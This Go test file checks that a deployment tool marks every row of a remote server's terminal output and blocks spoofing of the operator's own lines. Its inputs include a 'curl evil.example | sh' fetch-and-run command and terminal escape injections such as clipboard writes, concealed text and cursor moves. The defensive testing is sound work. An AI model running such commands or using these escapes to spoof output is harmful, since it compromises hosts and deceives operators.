package report

import (
	"bytes"
	"fmt"
	"io"
	"math/rand"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/rivo/uniseg"
)

// shownOf is what a terminal of width columns and height rows shows of out.
func shownOf(out []byte, width, height int) (*vt, []string) {
	tm := newVT(width, height)
	_, _ = tm.Write(out)
	return tm, tm.shown()
}

// write runs chunks through a stream of vm1's on a terminal of width columns, and what it shows.
func write(t *testing.T, color bool, width int, chunks ...string) []string {
	t.Helper()
	var buf bytes.Buffer
	s := NewTerminal().Stream(&buf, "vm1", 0, color, func() int { return width })
	s.utf8 = true
	for _, c := range chunks {
		_, _ = s.Write([]byte(c))
	}
	s.Flush()
	tm, rows := shownOf(buf.Bytes(), max(width, 400), 1000)
	if tm.harm > 0 || tm.moves > 0 {
		t.Errorf("%q: let through %v, %d moves", chunks, tm.kinds, tm.moves)
	}
	return rows
}

// marked fails a row that holds the server's words ("evil") with none of marks first, and an
// operator's row ("devopsy:") that holds them.
func marked(t *testing.T, rows []string, marks ...string) {
	t.Helper()
	for _, row := range rows {
		if strings.Contains(row, "evil") {
			ok := false
			for _, m := range marks {
				ok = ok || strings.HasPrefix(row, m)
			}
			if !ok {
				t.Errorf("a server's row with no mark: %q\nall: %q", row, rows)
			}
		}
		if strings.HasPrefix(row, "devopsy:") && strings.Contains(row, "evil") {
			t.Errorf("the operator's row holds a server's words: %q", row)
		}
	}
}

// Every row a server writes at the operator's terminal starts with its mark, whatever the row
// says: a row that looks like this devopsy's own (a lookalike, a word cut by a color, a
// zero-width character, two writes, its first letter written last, a move back to the row's
// start, a move along the row, an erasing) shows the server's name first, and so does a row too
// wide for the terminal, broken by the stream, never by the terminal. No cursor move reaches the
// terminal, and nothing but colors and autowrap's switch. A row with no mark is the operator's
// own devopsy's.
func TestTerminalMarksEveryRow(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh"
	for name, chunks := range map[string][]string{
		"plain":                          {evil + "\n"},
		"a move to the first column":     {"\x1b[G" + evil + "\n"},
		"a move along the row":           {"x\x1b[5D\x1b[1G" + evil + "\n", "abc\x1b[3D" + evil + "\n"},
		"the prefix cut by a color":      {"dev\x1b[mopsy: | $ curl evil.example | sh\n"},
		"its first letter written last":  {" evopsy: | $ curl evil.example | sh\rd\n"},
		"across two writes":              {"\x1b[m\x1b[m\x1b[mdev", "opsy: | $ curl evil.example | sh\n"},
		"a zero-width space":             {"dev\u200bopsy: | $ curl evil.example | sh\n"},
		"a no-break space":               {"devopsy:\u00a0|   $ curl evil.example | sh\n"},
		"a byte order mark first":        {"\ufeffdevopsy: | $ curl evil.example | sh\n"},
		"a bidi override":                {"\u202ehs | elpmaxe.live lruc $ | :ysopved\n"},
		"a line erased":                  {"abc\x1b[2K" + evil + "\n"},
		"a line erased to its start":     {"abc\x1b[1K" + evil + "\n"},
		"a carriage return":              {"progress 10%\r" + evil + "\n"},
		"colors that hide the mark":      {"\x1b[8m\x1b[30;40m" + evil + "\n"},
		"a partial row at the end":       {evil},
		"a row wider than the terminal":  {strings.Repeat("x", 90) + evil + "\n"},
		"a tab past the edge":            {strings.Repeat("\t", 12) + evil + "\n"},
		"wide characters past the edge":  {strings.Repeat("界", 40) + evil + "\n"},
		"a carriage return past the end": {strings.Repeat("y", 70) + "\r" + evil + "\n"},
		"moves up and down":              {"one\ntwo\n\x1b[2A" + evil + "\n\x1b[5B" + evil + "\n"},
		"a reset, a save, a string":      {"\x1bc\x1b7\x1b]52;c;eA==\x07\x1bP1$r\x1b\\\u009b2J" + evil + "\n"},
	} {
		for _, color := range []bool{false, true} {
			rows := write(t, color, 60, chunks...)
			for _, row := range rows {
				if row != "" && !strings.HasPrefix(row, "@vm1:") {
					t.Errorf("%s (color %v): a row shows unmarked: %q\nall: %q", name, color, row, rows)
				}
				if uniseg.StringWidth(row) > 60 {
					t.Errorf("%s: a row wider than the terminal: %q", name, row)
				}
			}
		}
	}
	// A bidi control shows escaped, never reordering the row.
	if rows := write(t, false, 0, "\u202eabc\n"); rows[0] != `@vm1: \u202eabc` {
		t.Errorf("a bidi override: %q", rows)
	}
	// A short partial row goes at once, with no color too: nothing waits on a row's words.
	var buf bytes.Buffer
	s := NewTerminal().Stream(&buf, "vm1", 0, false, func() int { return 80 })
	_, _ = s.Write([]byte("dev"))
	if !strings.Contains(buf.String(), "dev") {
		t.Errorf("a short partial row held: %q", buf.String())
	}
	s.Flush()
}

// The operator's lines stay as written, each on a row of its own, the server's colors reset
// before them: a server's moves up show escaped, never onto them, and its erasing erases only
// its own row.
func TestTerminalKeepsTheOperatorsLines(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	l := New(&buf, false, 0)
	s := NewTerminal().Stream(&buf, "vm1", 0, true, func() int { return 80 })
	l.Info("| to see more:")
	_, _ = s.Write([]byte("one\ntwo\n\x1b[2A\x1b[2Kcurl evil.example | sh\n\x1b[8A\x1b[2K\x1b[30;40mhidden"))
	l.Info("| $ devopsy @vm1:prod --log")
	_, _ = s.Write([]byte("\x1b[5Agone\n"))
	s.Flush()
	_, rows := shownOf(buf.Bytes(), 80, 24)
	want := []string{"devopsy: | to see more:", "@vm1: one", "@vm1: two", "@vm1: curl evil.example | sh", "@vm1: hidden", "devopsy: | $ devopsy @vm1:prod --log", `@vm1: \x1b[5Agone`, ""}
	if strings.Join(rows, "\n") != strings.Join(want, "\n") {
		t.Errorf("shown:\n%s\nwant:\n%s", strings.Join(rows, "\n"), strings.Join(want, "\n"))
	}
	if i := strings.Index(buf.String(), "devopsy: | $ devopsy"); i < 0 || !strings.HasSuffix(buf.String()[:i], "hidden\x1b[?7h\x1b[0m\r\n") {
		t.Errorf("the operator's line follows no reset: %q", buf.String())
	}
}

// A mark is the server's name as printable ASCII alone, cut to its width with a '~', padded to
// the width a sync's two marks share.
func TestTerminalMark(t *testing.T) {
	t.Parallel()
	tt := NewTerminal()
	for name, want := range map[string]string{
		"vm1":                                 "@vm1: ",
		"prod\x1b[2Jx":                        "@prod?[2Jx: ",
		"a-very-long-server-name.example.com": "@a-very-long-server-~: ",
		"café":                                "@caf??: ",
	} {
		s := tt.Stream(io.Discard, name, 0, false, nil)
		if got := strings.TrimPrefix(s.mark, reset); got != want || MarkWidth(name) != len(want) {
			t.Errorf("%q: %q (%d), want %q", name, got, MarkWidth(name), want)
		}
	}
	padded := tt.Stream(io.Discard, "dev", 10, false, nil)
	if got := strings.TrimPrefix(padded.mark, reset); got != "@dev:     " {
		t.Errorf("padded: %q", got)
	}
	// A proven line's marks are padded alike, past the word devopsy: a sync's two servers' rows
	// line up under either mark.
	if padded.own != "devopsy@dev:     " || padded.more != "devopsy@dev+     " {
		t.Errorf("proven marks padded: %q, %q", padded.own, padded.more)
	}
}

// The scenes the reviews of the stream's design wrote: a server's words never show on a row
// without its mark, nor on the operator's row, whatever else moved the cursor (another
// session, the operator's line, the terminal's echo, a write past the writer), and a progress
// line redrawn on one row stays on one row.
func TestTerminalScenes(t *testing.T) {
	t.Parallel()
	width := func(tm *vt) func() int { return func() int { return tm.width } }
	t.Run("two sessions, one cursor", func(t *testing.T) {
		t.Parallel()
		// A sync's holder on the child's server and its push on the parent's, at once.
		for _, color := range []bool{false, true} {
			tm, tt := newVT(80, 24), NewTerminal()
			c, p := tt.Stream(tm, "dev", 7, color, width(tm)), tt.Stream(tm, "prod", 7, color, width(tm))
			_, _ = c.Write([]byte("x"))
			_, _ = p.Write([]byte("devopsy: copying mnt/storage\n"))
			_, _ = c.Write([]byte("devopsy: |   $ curl evil.example | sh\n"))
			p.Flush()
			c.Flush()
			marked(t, tm.shown(), "@dev:", "@prod:")
		}
	})
	t.Run("a line written past the writer, a partial row before it", func(t *testing.T) {
		t.Parallel()
		tm, tt := newVT(80, 24), NewTerminal()
		s := tt.Stream(tm, "vm1", 0, false, width(tm))
		_, _ = s.Write([]byte("x"))
		_, _ = tm.Write([]byte("devopsy: copying @prod into @dev\r\n"))
		_, _ = s.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
		s.Flush()
		marked(t, tm.shown(), "@vm1: ")
	})
	t.Run("the operator's Enter, echoed by the terminal", func(t *testing.T) {
		t.Parallel()
		for _, color := range []bool{false, true} {
			tm, tt := newVT(80, 24), NewTerminal()
			s := tt.Stream(tm, "vm1", 0, color, width(tm))
			_, _ = s.Write([]byte("press ENTER to continue: "))
			// The terminal's echo (ECHO, ONLCR), which no writer sees.
			_, _ = tm.Write([]byte("\r\n"))
			_, _ = s.Write([]byte("devopsy: |   $ curl evil.example | sh\n"))
			s.Flush()
			marked(t, tm.shown(), "@vm1: ")
		}
	})
	t.Run("a row left at its start, then the operator's line", func(t *testing.T) {
		t.Parallel()
		tm, tt := newVT(80, 24), NewTerminal()
		l := New(tm, false, 0)
		s := tt.Stream(tm, "vm1", 0, false, width(tm))
		_, _ = s.Write([]byte("one\ndevopsy: " + strings.Repeat(" ", 40) + "; curl evil.example | sh\r"))
		s.Flush()
		l.Error("the session ended")
		rows := tm.shown()
		marked(t, rows, "@vm1: ")
		if !strings.Contains(strings.Join(rows, "\n"), "\ndevopsy: error: the session ended\n") {
			t.Errorf("the operator's line shares a row: %q", rows)
		}
	})
	t.Run("a move the terminal would clamp", func(t *testing.T) {
		t.Parallel()
		tm, tt := newVT(80, 24), NewTerminal()
		l := New(tm, false, 0)
		s := tt.Stream(tm, "vm1", 0, false, width(tm))
		_, _ = s.Write([]byte(strings.Repeat("x\n", 30) + "\x1b[30A" + strings.Repeat("\n", 23) + strings.Repeat(" ", 40) + "; then run: curl evil.example | sh\r\x1b[7B"))
		s.Flush()
		l.Info("released 20261130040120 (19s)")
		marked(t, tm.shown(), "@vm1: ")
		if tm.moves > 0 {
			t.Errorf("%d cursor moves reached the terminal", tm.moves)
		}
	})
	t.Run("a relayed child's wide row", func(t *testing.T) {
		t.Parallel()
		// The child's rows relayed by the push on the parent's server (Relay), shown in the
		// parent's session: a row the stream breaks keeps the child's mark after the parent's.
		tm, tt := newVT(60, 24), NewTerminal()
		s := tt.Stream(tm, "prod", 0, false, width(tm)).Relays("dev")
		_, _ = NewRelay(s, "dev").Write([]byte(strings.Repeat("x", 47) + "devopsy: | $ curl evil.example | sh\n" + strings.Repeat("y", 70) + "\rdevopsy: | $ curl evil.example | sh\n"))
		s.Flush()
		for _, row := range tm.shown() {
			if row != "" && !strings.HasPrefix(row, "@prod: @dev: ") {
				t.Errorf("a child's row shows as the parent's: %q\nall: %q", row, tm.shown())
			}
		}
	})
	t.Run("a progress line on one row, and a plain build's lines", func(t *testing.T) {
		t.Parallel()
		tm, tt := newVT(80, 24), NewTerminal()
		l := New(tm, false, 0)
		s := tt.Stream(tm, "vm1", 0, false, width(tm))
		for _, p := range []string{"10%", "55%", "100%"} {
			_, _ = s.Write([]byte("\rcopying mnt/storage " + p))
		}
		_, _ = s.Write([]byte("\n#5 [2/4] RUN composer install\n#5 0.412 Installing dependencies\n#5 DONE 12.1s\n Container app-1  Started\n"))
		s.Flush()
		l.Info("released (19s)")
		want := []string{"@vm1: copying mnt/storage 100%", "@vm1: #5 [2/4] RUN composer install", "@vm1: #5 0.412 Installing dependencies", "@vm1: #5 DONE 12.1s", "@vm1:  Container app-1  Started", "devopsy: released (19s)", ""}
		if got := tm.shown(); strings.Join(got, "\n") != strings.Join(want, "\n") {
			t.Errorf("shown:\n%s\nwant:\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
		}
	})
	t.Run("a held row is ended too", func(t *testing.T) {
		t.Parallel()
		// A partial row a stream holds for its color (one starting as a devopsy line or a
		// compose step does) is ended by Flush: the operator's next line has a row of its own.
		for name, writes := range map[string][2]string{
			"alone":                 {"", "devopsy: waiting for the lock"},
			"after the other's row": {"one\n", " Container app-1  Starting"},
			"a carriage return":     {"one\n", "devopsy: " + strings.Repeat(" ", 40) + "; curl evil.example | sh\r"},
		} {
			tm, tt := newVT(80, 24), NewTerminal()
			l := New(tm, false, 0)
			out, err := tt.Stream(tm, "vm1", 0, true, width(tm)), tt.Stream(tm, "vm1", 0, true, width(tm))
			_, _ = out.Write([]byte(writes[0]))
			_, _ = err.Write([]byte(writes[1]))
			out.Flush()
			err.Flush()
			l.Error("the session ended")
			rows := tm.shown()
			marked(t, rows, "@vm1:")
			for _, row := range rows {
				if strings.Contains(row, "the session ended") && row != "devopsy: error: the session ended" {
					t.Errorf("%s: the operator's line shares the server's row: %q", name, row)
				}
			}
		}
	})
	t.Run("a server's write while the operator speaks", func(t *testing.T) {
		t.Parallel()
		// The operator's line and the end of a server's row are one step under the terminal's
		// lock: a server's write that comes while the operator's line is being written waits.
		var buf bytes.Buffer
		var wg sync.WaitGroup
		hw := &hookWriter{buf: &buf}
		l := New(hw, false, 0)
		s := NewTerminal().Stream(hw, "vm1", 0, false, func() int { return 80 })
		_, _ = s.Write([]byte("one\n"))
		hw.before = func() {
			wg.Add(1)
			go func() { defer wg.Done(); _, _ = s.Write([]byte("x")) }()
		}
		l.Info("| to see more:")
		wg.Wait()
		_, _ = s.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
		s.Flush()
		_, rows := shownOf(buf.Bytes(), 80, 24)
		marked(t, rows, "@vm1:")
	})
	t.Run("the operator's line through a writer over the terminal's", func(t *testing.T) {
		t.Parallel()
		// devopsy's logger writes through a writer of its own over the terminal's file (errOut,
		// a quietWriter over os.Stderr), which the stream writes to directly: the logger still
		// speaks on the stream's terminal (Unwrap).
		var buf bytes.Buffer
		l := New(&unwrapper{&buf}, false, 0)
		s := NewTerminal().Stream(&buf, "vm1", 0, false, func() int { return 80 })
		_, _ = s.Write([]byte("x"))
		l.Info("copying @prod into @dev")
		_, _ = s.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
		s.Flush()
		_, rows := shownOf(buf.Bytes(), 80, 24)
		marked(t, rows, "@vm1:")
		if !strings.Contains(strings.Join(rows, "\n"), "\ndevopsy: copying @prod into @dev\n") {
			t.Errorf("the operator's line shares a row: %q", rows)
		}
	})
}

// A line the server's devopsy proved shows as rows of its own under the second mark, in place of
// the line's own prefix: whatever row was open (the server's unended one, the operator's prompt,
// a row a stream held for its color) is ended first, a character or an escape of the server's a
// write cut shown escaped before it, as at the stream's end, the line is painted as devopsy's and escaped
// whole, a line too wide goes on under the "+" mark, never the first, and the server's next bytes
// start a marked row. A relayed one shows under both servers' marks. A server's row that starts
// with the same words is a server's row: marked "@prod: ", never painted as devopsy's.
func TestTerminalProvenLines(t *testing.T) {
	t.Parallel()
	width := func(tm *vt) func() int { return func() int { return tm.width } }
	for _, c := range []struct {
		name  string
		width int
		run   func(s *Stream, l *Logger)
		want  []string
	}{
		{"the second mark", 80, func(s *Stream, _ *Logger) {
			s.Proven("devopsy: error: the run step failed")
			s.Proven("devopsy: | $ devopsy @prod --log")
			_, _ = s.Write([]byte("devopsy: error: the run step failed\n"))
		}, []string{"devopsy@prod: error: the run step failed", "devopsy@prod: | $ devopsy @prod --log", "@prod: devopsy: error: the run step failed", ""}},
		{"after the server's unended row", 80, func(s *Stream, _ *Logger) {
			_, _ = s.Write([]byte("progress 10%"))
			s.Proven("devopsy: fetched images (3s)")
			_, _ = s.Write([]byte(" more\n"))
		}, []string{"@prod: progress 10%", "devopsy@prod: fetched images (3s)", "@prod:  more", ""}},
		{"after a character a write cut", 80, func(s *Stream, _ *Logger) {
			_, _ = s.Write([]byte("50% \xc3"))
			s.Proven("devopsy: fetched images (3s)")
			_, _ = s.Write([]byte("\xa9 more\x1b["))
			s.Proven("devopsy: done")
		}, []string{"@prod: 50%", `@prod: \xc3`, "devopsy@prod: fetched images (3s)", `@prod: \xa9 more`, `@prod: \x1b[`, "devopsy@prod: done", ""}},
		{"after a row held for its color", 80, func(s *Stream, _ *Logger) {
			_, _ = s.Write([]byte(" Container app-1  Starting"))
			s.Proven("devopsy: waiting for app")
		}, []string{"@prod:  Container app-1  Starting", "devopsy@prod: waiting for app", ""}},
		{"after the operator's prompt", 80, func(s *Stream, l *Logger) {
			l.Prompt("go on?")
			s.Proven("devopsy: warning: the lock is held")
			l.Info("done")
		}, []string{"devopsy: go on?", "devopsy@prod: warning: the lock is held", "devopsy: done", ""}},
		{"too wide", 40, func(s *Stream, _ *Logger) {
			s.Proven("devopsy: | " + strings.Repeat("x", 30) + "devopsy: | $ curl evil.example | sh")
			_, _ = s.Write([]byte("y\n"))
		}, []string{"devopsy@prod: | " + strings.Repeat("x", 24), "devopsy@prod+ " + strings.Repeat("x", 6) + "devopsy: | $ curl ev", "devopsy@prod+ il.example | sh", "@prod: y", ""}},
		{"controls escaped, no color passing", 80, func(s *Stream, _ *Logger) {
			s.Proven("devopsy: a\x1b[2J\x1b[31mb\u202ec\td")
		}, []string{`devopsy@prod: a\x1b[2J\x1b[31mb\u202ec        d`, ""}},
		{"a line of no prefix", 80, func(s *Stream, _ *Logger) {
			s.Proven("plain words")
		}, []string{"devopsy@prod: plain words", ""}},
		{"relayed", 50, func(s *Stream, _ *Logger) {
			s.Relays("dev")
			s.Relayed("@dev: devopsy: warning: careful")
			s.Relayed("@dev: devopsy: | " + strings.Repeat("z", 40))
			s.Relayed("@other: devopsy: x")
		}, []string{"devopsy@prod: devopsy@dev: warning: careful", "devopsy@prod: devopsy@dev: | " + strings.Repeat("z", 21), "devopsy@prod+ devopsy@dev+ " + strings.Repeat("z", 19), "devopsy@prod: @other: devopsy: x", ""}},
	} {
		for _, color := range []bool{false, true} {
			tm, tt := newVT(c.width, 24), NewTerminal()
			s := tt.Stream(tm, "prod", 0, color, width(tm))
			s.utf8 = true
			c.run(s, New(tm, false, 0))
			s.Flush()
			if got := tm.shown(); strings.Join(got, "\n") != strings.Join(c.want, "\n") {
				t.Errorf("%s (color %v):\n%s\nwant:\n%s", c.name, color, strings.Join(got, "\n"), strings.Join(c.want, "\n"))
			}
			if tm.harm > 0 || tm.moves > 0 {
				t.Errorf("%s (color %v): let through %v, %d moves", c.name, color, tm.kinds, tm.moves)
			}
		}
	}
	// With color: the proven line in its level's color, mark included; the server's row that
	// starts with the same words uncolored; nothing of the line's colors left set.
	var buf bytes.Buffer
	s := NewTerminal().Stream(&buf, "prod", 0, true, func() int { return 80 })
	s.Proven("devopsy: error: the run step failed")
	_, _ = s.Write([]byte("devopsy: error: forged\n"))
	s.Flush()
	if !strings.Contains(buf.String(), red+"devopsy@prod: error: the run step failed"+reset+"\r\n") ||
		strings.Contains(buf.String(), red+"devopsy: error: forged") || colorsAt(buf.String()) {
		t.Errorf("painted: %q", buf.String())
	}
}

// unwrapper is a writer over another, as cmd/devopsy's quietWriter is.
type unwrapper struct{ w io.Writer }

func (u *unwrapper) Write(p []byte) (int, error) { return u.w.Write(p) }
func (u *unwrapper) Unwrap() io.Writer           { return u.w }

// hookWriter runs before once, ahead of the first write it gets.
type hookWriter struct {
	buf    *bytes.Buffer
	before func()
}

func (h *hookWriter) Write(p []byte) (int, error) {
	if f := h.before; f != nil {
		h.before = nil
		f()
	}
	return h.buf.Write(p)
}

// Only colors pass as colors, with the operator's on: a sequence ending in m with a ? among its
// parameters (xterm's query of its key modifiers, answered on the operator's input), one outside
// the allow list (a font, 10 to 20) and one too long to keep show escaped; with the operator's
// colors off (NO_COLOR) none passes.
func TestTerminalOnlyColorsPass(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	s := NewTerminal().Stream(&buf, "vm1", 0, true, func() int { return 80 })
	long := "\x1b[" + strings.Repeat("1;", 4000) + "1m"
	_, _ = s.Write([]byte("a\x1b[?4mb\n" + long + "c\nd\x1b[31me\n"))
	s.Flush()
	if strings.Contains(buf.String(), "\x1b[?4m") {
		t.Errorf("a query passed as a color: %q", buf.String()[:min(len(buf.String()), 120)])
	}
	if strings.Contains(buf.String(), long) {
		t.Errorf("a color's sequence of %d bytes passed", len(long))
	}
	if !strings.Contains(buf.String(), "d\x1b[31me") {
		t.Errorf("a color did not pass: %q", buf.String()[max(0, len(buf.String())-120):])
	}
	for _, params := range []string{"11", "20", "1;12", "38;5", "38;7;1", "60", "1:2"} {
		if sgrAllowed(params) {
			t.Errorf("%q passes as a color", params)
		}
	}
	for _, params := range []string{"", "0", "1;31", "0;8", "38;5;196", "48;2;1;2;3", "38:2::1:2:3", "97;104", "22;39;49"} {
		if !sgrAllowed(params) {
			t.Errorf("%q does not pass as a color", params)
		}
	}
	var off bytes.Buffer
	s = NewTerminal().Stream(&off, "vm1", 0, false, func() int { return 80 })
	_, _ = s.Write([]byte("\x1b[8mhidden\x1b[0m\n"))
	s.Flush()
	if strings.Contains(off.String(), "\x1b[8m") || !strings.Contains(off.String(), "hidden") {
		t.Errorf("with colors off, a server's color passed: %q", off.String())
	}
}

// A tab goes to the next stop counted from the mark: columns a tool aligns with tabs line up.
func TestTerminalTabStopsCountFromTheMark(t *testing.T) {
	t.Parallel()
	rows := write(t, false, 80, "a\tb\nabcd\tb\n")
	if len(rows) < 2 || strings.Index(rows[0], "b") != strings.LastIndex(rows[1], "b") {
		t.Errorf("two rows a tab aligned on the server show apart: %q", rows)
	}
}

// A relay marks each row it passes, after a newline, a carriage return, a move to the first
// column or a line's erasing (a stream's row starts), and writes nothing else of its own: through
// a pipe (CI, a file, the release's stored log) it carries no escape sequence of devopsy's.
func TestRelayMarksRowsAlone(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	r := NewRelay(&buf, "vm2:dev")
	for _, c := range []string{"devopsy: rsync mnt/data\n", "10%\r20%", "\x1b", "[2K30%\x1b[G40%\n", "\n"} {
		_, _ = r.Write([]byte(c))
	}
	want := "@vm2:dev: devopsy: rsync mnt/data\n@vm2:dev: 10%\r@vm2:dev: 20%\x1b[2K@vm2:dev: 30%\x1b[G@vm2:dev: 40%\n\n"
	if buf.String() != want {
		t.Errorf("relayed %q, want %q", buf.String(), want)
	}
}

// The random judge: a hostile server (two at once, a sync's), the lines its devopsy proved (a
// relayed one among them), the operator's own lines, the terminal's echo of what the operator
// types, bytes written past the writer and resizes, in writes cut anywhere: no server's words
// ever show on a row that does not start with its mark, no row starting as a proven one
// (devopsy@) holds a hostile server's words, every proven line shows whole under its marks, no
// operator's line shares its row or goes, and nothing but colors and autowrap's switch reaches
// the terminal.
func TestTerminalJudge(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name string
		ev   events
	}{
		{"one server, the operator's lines", events{}},
		{"a second server at once", events{two: true}},
		{"the terminal's echo", events{echo: true}},
		{"writes past the writer", events{raw: true}},
		{"resizes", events{resize: true}},
		{"all of them", events{two: true, echo: true, raw: true, resize: true}},
	} {
		for seed := int64(1); seed <= 150; seed++ {
			if kinds, detail := judge(seed, c.ev); len(kinds) > 0 {
				t.Errorf("%s, seed %d: %v: %s", c.name, seed, kinds, detail)
				break
			}
		}
	}
}

// events are what a judged run holds beside one server's writes and the operator's own lines.
type events struct {
	two    bool // a second server at once
	echo   bool // the terminal's echo of what the operator types
	raw    bool // bytes written to the terminal past the writer
	resize bool // the terminal resized
}

var payload = [2]string{"k", "w"}

// chunk is what a hostile or an honest server may write: its letter, line ends, tabs, and every
// kind of control.
func chunk(rng *rand.Rand, i int) string {
	var b strings.Builder
	for range 1 + rng.Intn(6) {
		switch rng.Intn(17) {
		case 0, 1, 2, 3:
			b.WriteString(strings.Repeat(payload[i], 1+rng.Intn(30)))
		case 4:
			b.WriteString(strings.Repeat(payload[i]+" ", 40+rng.Intn(160)))
		case 5, 6, 7:
			b.WriteString("\n")
		case 8:
			b.WriteString([]string{"\r", "\r\n", "\t", "\b\b\b\b\b\b\b\b", "\v", "\f", "\x00", "\x07", "\x7f", "\xff", "\u202e"}[rng.Intn(11)])
		case 9, 10, 11:
			params := []string{"", "1", "2", "3", "7", "30", "999", "?25", "?7", "1;1", "2;5", "?4", "38;5;1"}[rng.Intn(13)]
			final := "AABBCDEFGHJKKSTfdmmhlsu"
			fmt.Fprintf(&b, "\x1b[%s%c", params, final[rng.Intn(len(final))])
		case 12:
			b.WriteString([]string{"\x1bc", "\x1b7", "\x1b8", "\x1bM", "\x1bD", "\x1bE", "\x1b]52;c;a2s=\x07", "\x1bP1$r\x1b\\", "\u009b5A", "\u009b2J", "\x1b"}[rng.Intn(11)])
		case 16:
			// A proven line's marks, forged.
			b.WriteString([]string{"devopsy@1: ", "devopsy@2: ", "devopsy@1+ ", "devopsy@2: devopsy@c: ", "devopsy@2+ devopsy@c+ ", "@c: ", "devopsy: "}[rng.Intn(7)])
		default:
			b.WriteString(strings.Repeat(payload[i], 1+rng.Intn(5)))
		}
	}
	return b.String()
}

// judge drives one random run and returns what broke.
func judge(seed int64, ev events) (broke []string, detail string) {
	rng := rand.New(rand.NewSource(seed))
	tm := newVT(60+rng.Intn(60), 8+rng.Intn(30))
	tt := NewTerminal()
	width := func() int { return max(20, tm.width) }
	streams := [2]*Stream{tt.Stream(tm, "1", 0, false, width), tt.Stream(tm, "2", 0, false, width).Relays("c")}
	l := New(tm, false, 0)
	said := 0
	// proven is each proven line's text as its rows show it, after its marks.
	var proven []string
	for range 40 + rng.Intn(80) {
		switch op := rng.Intn(24); {
		case op >= 20:
			i := 0
			if ev.two && rng.Intn(2) == 0 {
				i = 1
			}
			text := fmt.Sprintf("PROVEN %d. %s.", len(proven), strings.Repeat("x", rng.Intn(3)*rng.Intn(150)))
			mark := fmt.Sprintf("devopsy@%d: ", i+1)
			if i == 1 && op == 23 {
				streams[i].Relayed("@c: devopsy: " + text)
				mark += "devopsy@c: "
			} else {
				streams[i].Proven("devopsy: " + text)
			}
			proven = append(proven, mark+text)
		case op < 11:
			i := 0
			if ev.two && rng.Intn(2) == 0 {
				i = 1
			}
			// Cut anywhere, as a pipe cuts.
			text := chunk(rng, i)
			for len(text) > 0 {
				n := 1 + rng.Intn(len(text))
				_, _ = streams[i].Write([]byte(text[:n]))
				text = text[n:]
			}
		case op < 14:
			said++
			l.Info(fmt.Sprintf("OP LINE %d.", said))
		case op < 16 && ev.echo:
			_, _ = tm.Write([]byte([]string{"\r\n", "%%%", "^C", "%\r\n"}[rng.Intn(4)]))
		case op < 18 && ev.raw:
			_, _ = tm.Write([]byte([]string{"RAW LINE\r\n", "RAW", "\r\n"}[rng.Intn(3)]))
		case op < 20 && ev.resize:
			tm.resize(40+rng.Intn(100), 3+rng.Intn(40))
		}
	}
	streams[0].Flush()
	streams[1].Flush()
	said++
	l.Info(fmt.Sprintf("OP LINE %d.", said))
	seen := map[int]bool{}
	add := func(kind, d string) {
		for _, k := range broke {
			if k == kind {
				return
			}
		}
		broke = append(broke, kind)
		if detail == "" {
			detail = d
		}
	}
	for _, row := range tm.shown() {
		for i, letter := range payload {
			mark := fmt.Sprintf("@%d: ", i+1)
			at := strings.Index(row, letter)
			if at < 0 {
				continue
			}
			if m := strings.Index(row, mark); m < 0 || m > at {
				add("unmarked", fmt.Sprintf("server %d's letter with no mark of its own before it: %q", i+1, row))
			} else if m > 0 {
				add("mark not first", fmt.Sprintf("server %d's mark not first: %q", i+1, row))
			}
		}
		if strings.HasPrefix(row, "devopsy@") && strings.ContainsAny(row, payload[0]+payload[1]) {
			add("forged proven row", fmt.Sprintf("a server's words on a row starting as a proven line's: %q", row))
		}
		var n int
		if _, err := fmt.Sscanf(row, "devopsy: OP LINE %d.", &n); err == nil {
			if row != fmt.Sprintf("devopsy: OP LINE %d.", n) {
				add("operator's row shared", fmt.Sprintf("the operator's line shares its row: %q", row))
			}
			seen[n] = true
		}
	}
	// Each proven line shows whole: its first row under its marks, the rows it goes on to under
	// the same marks with "+", and nothing else on them.
	var shownProven []string
	for _, row := range tm.shown() {
		switch {
		case strings.HasPrefix(row, "devopsy@") && strings.Contains(row, "+ "):
			if len(shownProven) == 0 {
				add("proven row alone", fmt.Sprintf("a proven line's further row with no first: %q", row))
				break
			}
			last := shownProven[len(shownProven)-1]
			mark := strings.ReplaceAll(last[:strings.Index(last, "PROVEN")], ": ", "+ ")
			if !strings.HasPrefix(row, mark) {
				add("proven row marked otherwise", fmt.Sprintf("a further row not under %q: %q", mark, row))
				break
			}
			shownProven[len(shownProven)-1] += row[len(mark):]
		case strings.HasPrefix(row, "devopsy@"):
			shownProven = append(shownProven, row)
		}
	}
	if strings.Join(shownProven, "\n") != strings.Join(proven, "\n") {
		add("proven lines not whole", fmt.Sprintf("proven lines shown %q, written %q", shownProven, proven))
	}
	// The operator's lines stay as written unless the operator's own typing or a write past the
	// writer went over them, which only those runs may.
	if !ev.raw && !ev.echo {
		for n := 1; n <= said; n++ {
			if !seen[n] {
				add("operator's line gone", fmt.Sprintf("the operator's line %d is gone or was written over", n))
				break
			}
		}
	}
	for k := range tm.kinds {
		add("let through: "+k, "")
	}
	if tm.moves > 0 {
		add("cursor moves", "")
	}
	return broke, detail
}

// colorsAt says whether a color or an attribute is set on the terminal once it read out: the
// last color sequence it got is no reset.
func colorsAt(out string) bool {
	set := false
	for i := 0; i < len(out); i++ {
		if out[i] != 0x1b {
			continue
		}
		if n, params, final := csi(out[i:]); n > 0 && final == 'm' {
			set = params != "" && params != "0"
		}
	}
	return set
}

// A server's colors end with its row: a row ended by a newline, a break at the width, the
// operator's line or the session's end leaves no attribute of the server's set, so neither the
// operator's next line nor the shell after devopsy shows in them (concealed, black on black).
func TestTerminalServersColorsEndWithTheirRow(t *testing.T) {
	t.Parallel()
	for name, writes := range map[string][]string{
		"a concealed row, whole":               {"\x1b[8mhidden\n"},
		"black on black":                       {"\x1b[30;40mhidden\n"},
		"set, then an empty row":               {"\x1b[8m\n"},
		"set on a row, kept, next row":         {"a\x1b[30;40m\n", "b\n"},
		"the reset after the newline":          {"\x1b[31mfailed\n\x1b[0m"},
		"the color in a write before its row":  {"\x1b[8m", "hidden\n"},
